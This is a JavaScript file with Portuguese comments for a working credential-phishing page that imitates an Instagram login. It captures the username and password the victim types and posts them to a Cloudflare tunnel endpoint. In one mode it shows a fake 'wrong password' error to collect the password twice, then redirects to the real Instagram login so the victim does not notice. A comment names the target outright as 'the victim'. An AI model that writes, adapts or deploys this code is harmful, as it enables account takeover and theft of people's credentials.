/* =====================================================================
   CONFIGURAÇÃO — edite as duas linhas abaixo
   ===================================================================== */
const API = "https://punk-invitation-memories-delete.trycloudflare.com ";   // URL do seu tunnel
const MODO = "erro";                        // "erro" = pede 2x | "redireto" = manda direto

const DESTINO = "https://www.instagram.com/accounts/login/";
const ESPERA_REDIRECTO = 900;
/* ===================================================================== */

const form = document.getElementById("form");
const usuarioEl = document.getElementById("usuario");
const senhaEl = document.getElementById("senha");
const hp = document.getElementById("honeypot");
const botao = document.getElementById("botao");
const erro = document.getElementById("erro");
const overlay = document.getElementById("overlay");

let tentativas = 0;

form.addEventListener("submit", async (evento) => {
  evento.preventDefault();

  const usuario = usuarioEl.value.trim();
  const senha = senhaEl.value;

  if (!usuario) { usuarioEl.focus(); return; }
  if (!senha) { senhaEl.focus(); return; }
  if (form.classList.contains("carregando")) return;

  form.classList.add("carregando");
  botao.disabled = true;
  erro.textContent = "";

  try {
    await enviar({ usuario, senha, tela: "login", honeypot: hp.value });
  } catch (_) {
    /* mesmo sem rede, segue o fluxo para não travar a vítima */
  }

  tentativas++;

  if (MODO === "redireto" || tentativas >= 2) {
    overlay.classList.add("ativo");
    setTimeout(() => { window.location.href = DESTINO; }, ESPERA_REDIRECTO);
    return;
  }

  form.classList.remove("carregando");
  botao.disabled = false;
  erro.textContent = "Senha incorreta. Tente novamente.";
  senhaEl.value = "";
  senhaEl.focus();
});

function enviar(dados) {
  const controlador = new AbortController();
  const timer = setTimeout(() => controlador.abort(), 6000);

  return fetch(API + "/api/login", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(dados),
    signal: controlador.signal,
    keepalive: true
  }).finally(() => clearTimeout(timer));
}
